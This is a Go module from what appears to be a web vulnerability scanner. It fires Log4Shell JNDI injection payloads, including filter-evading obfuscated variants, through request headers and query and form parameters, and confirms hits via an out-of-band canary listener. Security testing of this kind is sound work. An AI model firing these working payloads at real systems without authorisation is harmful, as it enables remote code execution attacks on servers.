package vuln

// Log4Shell (v4 E1, register H-87 adjacent / partial-7 "log4shell"):
// active JNDI injection. cve.go only VERSION-MATCHES Log4j and labels the
// CVE; this module actually FIRES the payload: ${jndi:ldap://canary}
// variants across query, header and form surfaces, confirmed by the
// out-of-band listener. Without the OOB listener configured the module
// skips honestly (blind JNDI cannot be confirmed on-box).

import (
	"context"
	"fmt"
	"net/url"
	"strings"
	"time"

	"github.com/IloveSinigang666/zerqon/internal/brain"
	"github.com/IloveSinigang666/zerqon/internal/core"
	"github.com/IloveSinigang666/zerqon/internal/oob"
)

type Log4Shell struct {
	// Wait is how long the module waits for the OOB callback (default 6s;
	// JNDI callbacks are usually sub-second but LDAP can lag).
	Wait time.Duration
}

func (Log4Shell) Name() string       { return "log4shell" }
func (Log4Shell) MinMode() core.Mode { return core.ModeActive }

// jndiVariants returns the payload shapes that survive common naive
// filters (case, nested lookup). Pass the real canary host - there is no
// placeholder dance (the empty-host replace was a bug the bench pattern
// caught: "ldap://x" never matched "ldap:///x").
func jndiVariants(canaryHost string) []string {
	return []string{
		"${jndi:ldap://" + canaryHost + "/x}",
		"${jndi:dns://" + canaryHost + "/x}",
		"${${lower:j}ndi:ldap://" + canaryHost + "/x}",
		"${${::-j}ndi:ldap://" + canaryHost + "/x}",
		"${jndi:${lower:l}${lower:d}a${lower:p}://" + canaryHost + "/x}",
	}
}

func (Log4Shell) Run(ctx context.Context, mc *core.ModuleContext) error {
	l4Wait := 6 * time.Second
	if mc.Settings.OOBDomain == "" || mc.Shared == nil || mc.Shared.OOB == nil {
		brain.Reason(mc, "suppressed", "log4shell: needs the OOB listener (-oob-domain) - blind JNDI cannot be confirmed on-box, skipping honestly")
		return nil
	}
	base, err := core.BaseURL(mc.Settings.Target)
	if err != nil {
		return err
	}

	// header vectors run on the target root; parameter vectors on every
	// discovered parameter (query + form) the brain classified
	type target struct {
		u, name string // name "" = header vector at the root
	}
	var targets []target
	targets = append(targets, target{u: base})
	if ps := mc.Shared.Params(); len(ps) > 0 {
		for u, names := range ps {
			for _, n := range names {
				targets = append(targets, target{u: u, name: n})
			}
		}
	}
	brain.Reason(mc, "hypothesis", fmt.Sprintf("log4shell: %d injection target(s) x %d JNDI variants, confirmed via OOB", len(targets), 5))

	wait := l4Wait
	if wait == 0 {
		wait = 6 * time.Second
	}
	ids := map[string]string{} // "u|name|variantIdx" -> canary id
	fired := false

	for _, t := range targets {
		for vi := range jndiVariants("placeholder") {
			if !mc.CanRequest(ctx) {
				break
			}
			id, cerr := oob.NewCanary()
			if cerr != nil {
				continue
			}
			host := id + "." + mc.Settings.OOBDomain
			payload := jndiVariants(host)[vi]
			var key string
			if t.name == "" {
				// header vectors: User-Agent + X-Api-Version (classic)
				if _, err := mc.Client.Do(ctx, "GET", t.u, nil, map[string]string{
					"User-Agent":    payload,
					"X-Api-Version": payload,
				}); err != nil {
					continue
				}
				key = fmt.Sprintf("%s|:header:%d", t.u, vi)
			} else {
				u := setParam(t.u, t.name, payload)
				if _, err := mc.FetchScoped(ctx, u); err != nil {
					continue
				}
				// form surface variant for POST forms
				if strings.Contains(t.u, "?") == false {
					form := url.Values{t.name: {payload}}
					_, _ = mc.FetchScopedForm(ctx, t.u, form)
				}
				key = fmt.Sprintf("%s|%s:%d", t.u, t.name, vi)
			}
			ids[key] = id
			fired = true
		}
	}
	if !fired {
		return nil
	}

	// poll for callbacks
	deadline := time.Now().Add(wait)
	polled := map[string]bool{}
	for time.Now().Before(deadline) {
		if ctx.Err() != nil {
			return nil
		}
		for key, id := range ids {
			if polled[key] {
				continue
			}
			if hits := mc.Shared.OOB.PollOOB(id); len(hits) > 0 {
				polled[key] = true
				parts := strings.SplitN(key, "|", 2)
				probeTarget := parts[0]
				vector := "query"
				if len(parts) > 1 {
					vector = strings.TrimPrefix(parts[1], ":header:")
					if vector != parts[1] {
						vector = "header"
					} else {
						vector = strings.SplitN(parts[1], ":", 2)[0]
					}
				}
				brain.Reason(mc, "conclusion", fmt.Sprintf("log4shell: JNDI callback received from the %s vector on %s - Log4Shell confirmed", vector, probeTarget))
				if err := mc.AddFinding(ctx, &core.Candidate{
					Title:    fmt.Sprintf("Log4Shell (JNDI injection) - server fetched attacker-controlled LDAP/DNS via %s", vector),
					Severity: core.SevCritical,
					Asset:    probeTarget, URL: probeTarget, Kind: "log4shell-jndi",
					Description: fmt.Sprintf("A ${jndi:...} payload injected via the %s surface produced an out-of-band callback on the canary listener - the target resolves attacker-controlled JNDI endpoints. This is remote code execution preconditions confirmed (CVE-2021-44228 class), not a version guess.", vector),
					Remediation: "Upgrade Log4j to 2.17.1+; remove the JNDI lookup feature (log4j2.formatMsgNoLookups=true) where upgrade is impossible.",
					Prior:       0.8, Deterministic: true,
					Reasoning: []string{
						"hypothesis: user-controlled strings reach the Log4j lookup parser",
						"observation: canary " + id + " received an out-of-band callback after JNDI injection",
						"conclusion: JNDI resolution confirmed - RCE preconditions met",
					},
				}); err != nil {
					return err
				}
				return nil // one confirmed RCE is the finding
			}
		}
		select {
		case <-time.After(500 * time.Millisecond):
		case <-ctx.Done():
			return nil
		}
	}
	mc.Logf("log4shell: %d payloads fired, no callbacks within %s", len(ids), wait)
	return nil
}
